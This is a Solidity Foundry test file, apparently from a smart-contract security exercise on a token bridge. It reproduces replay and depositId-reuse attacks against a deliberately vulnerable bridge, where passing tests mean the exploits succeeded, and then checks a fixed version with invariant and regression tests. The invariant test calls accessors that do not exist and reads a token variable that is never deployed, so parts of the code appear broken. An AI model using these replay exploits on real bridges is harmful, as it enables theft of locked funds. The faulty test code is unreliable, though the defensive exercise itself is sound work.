// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/TokenBridge.sol";
import "../src/TokenBridgeFixed.sol";

// ─────────────────────────────────────────────────────────────────────────────
//  HELPERS
// ─────────────────────────────────────────────────────────────────────────────

contract BridgeDeployer is Test {
    SimpleToken token;
    address     relayer = address(0xDEAD);
    address     alice   = address(0xA11CE);
    address     bob     = address(0xB0B);

    uint256 constant BRIDGE_LIQUIDITY = 1_000_000e18;

    function deployVulnerable() internal returns (TokenBridge bridge) {
        token  = new SimpleToken(BRIDGE_LIQUIDITY * 2);
        bridge = new TokenBridge(relayer, address(token));

        // fund the bridge with tokens to release
        token.approve(address(bridge), BRIDGE_LIQUIDITY);
        bridge.fund(BRIDGE_LIQUIDITY);
    }

    function deployFixed() internal returns (TokenBridgeFixed bridge) {
        token  = new SimpleToken(BRIDGE_LIQUIDITY * 2);
        bridge = new TokenBridgeFixed(relayer, address(token));

        token.approve(address(bridge), BRIDGE_LIQUIDITY);
        bridge.fund(BRIDGE_LIQUIDITY);
    }

    /// Simulate a depositId the relayer observed on the source chain
    function makeDepositId(address user, uint256 amount, uint256 nonce)
        internal pure returns (bytes32)
    {
        return keccak256(abi.encodePacked(user, amount, nonce));
    }
}

// ─────────────────────────────────────────────────────────────────────────────
//  EXERCISE 2 — Exploit reproductions
//  All three tests are GREEN (passing) — green means the exploit succeeded.
// ─────────────────────────────────────────────────────────────────────────────

contract ExploitReproductionTest is BridgeDeployer {

    TokenBridge bridge;

    function setUp() public {
        bridge = deployVulnerable();
    }

    /// Exercise 2a: Relayer restart — same depositId released twice
    /// Models: relayer crashes mid-block, restarts, reprocesses event log
    function test_exploit_relayer_restart() public {
        bytes32 depositId = makeDepositId(alice, 100e18, 1);
        uint256 bridgeBefore = token.balanceOf(address(bridge));

        vm.startPrank(relayer);
        bridge.release(depositId, alice, 100e18);   // legitimate release
        bridge.release(depositId, alice, 100e18);   // replay after restart
        vm.stopPrank();

        assertEq(token.balanceOf(alice), 200e18,
            "alice received tokens twice");
        assertEq(token.balanceOf(address(bridge)), bridgeBefore - 200e18,
            "bridge drained by 200 — only 100 was ever deposited on source");
    }

    /// Exercise 2b: Chain reorg — source-chain block is rolled back,
    /// relayer already delivered the event, delivers it again post-reorg
    function test_exploit_reorg_double_pay() public {
        bytes32 depositId = makeDepositId(bob, 500e18, 42);

        vm.startPrank(relayer);
        bridge.release(depositId, bob, 500e18);   // pre-reorg delivery
        // source chain reorgs — deposit event replayed
        bridge.release(depositId, bob, 500e18);   // post-reorg re-delivery
        vm.stopPrank();

        assertEq(token.balanceOf(bob), 1000e18,
            "bob got 1000 — only 500 was locked on source chain");
    }

    /// Exercise 2c: Attacker constructs depositId collision
    /// Two different deposits produce the same depositId (weak hash input).
    /// First release goes to alice; second goes to attacker using same id.
    function test_exploit_depositId_reuse() public {
        address attacker = address(0xBAD);
        // Same nonce used for two different users — depositId collision
        bytes32 depositId = makeDepositId(alice, 100e18, 1);

        vm.startPrank(relayer);
        bridge.release(depositId, alice,   100e18);
        bridge.release(depositId, attacker, 100e18);  // reuse accepted
        vm.stopPrank();

        assertEq(token.balanceOf(attacker), 100e18,
            "attacker drained 100 tokens using alice's depositId");
    }
}

// ─────────────────────────────────────────────────────────────────────────────
//  INVARIANT TEST — Exercise 4
//  Invariant: bridge token balance must equal initial funding minus
//  legitimate (first-time) releases. No depositId counted twice.
// ─────────────────────────────────────────────────────────────────────────────

contract VulnerableBridgeHandler is BridgeDeployer {
    TokenBridge bridge;

    mapping(bytes32 => uint256) releasedAmounts;
    uint256 public totalLegitReleased;
    uint256 nonce;

    constructor() {
        bridge = deployVulnerable();
    }

    function releaseOnce(uint96 amount, uint8 userSeed) public {
        amount = uint96(bound(amount, 1e18, 10_000e18));
        address user = address(uint160(uint256(keccak256(abi.encode(userSeed)))));
        bytes32 did  = makeDepositId(user, amount, ++nonce);

        if (releasedAmounts[did] == 0) {
            totalLegitReleased += amount;
            releasedAmounts[did] = amount;
        }

        vm.prank(relayer);
        bridge.release(did, user, amount);
    }

    function replayRelease(uint96 amount, uint8 userSeed) public {
        if (nonce == 0) return;
        amount = uint96(bound(amount, 1e18, 10_000e18));
        address user = address(uint160(uint256(keccak256(abi.encode(userSeed)))));
        bytes32 did  = makeDepositId(user, amount, nonce); // reuse last nonce

        vm.prank(relayer);
        try bridge.release(did, user, amount) {} catch {}
    }
}

contract VulnerableBridgeInvariantTest is BridgeDeployer {
    VulnerableBridgeHandler handler;
    uint256 initialBridgeBalance;

    function setUp() public {
        handler = new VulnerableBridgeHandler();
        initialBridgeBalance = token.balanceOf(address(handler.bridge()));
        targetContract(address(handler));
    }

    /// Bridge balance should only decrease by legitimate (first-time) releases.
    /// Goes RED because the vulnerable bridge allows replays.
    function invariant_no_double_release() public view {
        uint256 bridgeBalance = handler.token().balanceOf(address(handler.bridge()));
        uint256 expected      = initialBridgeBalance - handler.totalLegitReleased();
        assertEq(bridgeBalance, expected,
            "BROKEN: bridge released more than it should — EDNI exploit succeeded");
    }
}

// ─────────────────────────────────────────────────────────────────────────────
//  REGRESSION TESTS — Exercise 4 (revert-fails)
//  Delete any fix and these go red.
// ─────────────────────────────────────────────────────────────────────────────

contract RegressionTest is BridgeDeployer {
    TokenBridgeFixed bridge;

    function setUp() public {
        bridge = deployFixed();
    }

    function test_regression_replay_reverts() public {
        bytes32 did = makeDepositId(alice, 100e18, 1);

        vm.startPrank(relayer);
        bridge.release(did, alice, 100e18);     // legitimate — succeeds
        vm.expectRevert(TokenBridgeFixed.AlreadyReleased.selector);
        bridge.release(did, alice, 100e18);     // replay — reverts
        vm.stopPrank();
    }

    function test_regression_reorg_replay_reverts() public {
        bytes32 did = makeDepositId(bob, 500e18, 7);

        vm.startPrank(relayer);
        bridge.release(did, bob, 500e18);
        vm.expectRevert(TokenBridgeFixed.AlreadyReleased.selector);
        bridge.release(did, bob, 500e18);       // post-reorg re-delivery
        vm.stopPrank();
    }

    function test_regression_depositId_reuse_reverts() public {
        address attacker = address(0xBAD);
        bytes32 did = makeDepositId(alice, 100e18, 1);

        vm.startPrank(relayer);
        bridge.release(did, alice, 100e18);
        vm.expectRevert(TokenBridgeFixed.AlreadyReleased.selector);
        bridge.release(did, attacker, 100e18);  // reuse rejected
        vm.stopPrank();

        assertEq(token.balanceOf(attacker), 0, "attacker got nothing");
    }

    function test_regression_single_release_succeeds() public {
        bytes32 did = makeDepositId(alice, 250e18, 99);
        vm.prank(relayer);
        bridge.release(did, alice, 250e18);
        assertEq(token.balanceOf(alice), 250e18);
        assertTrue(bridge.released(did), "depositId marked released");
    }
}
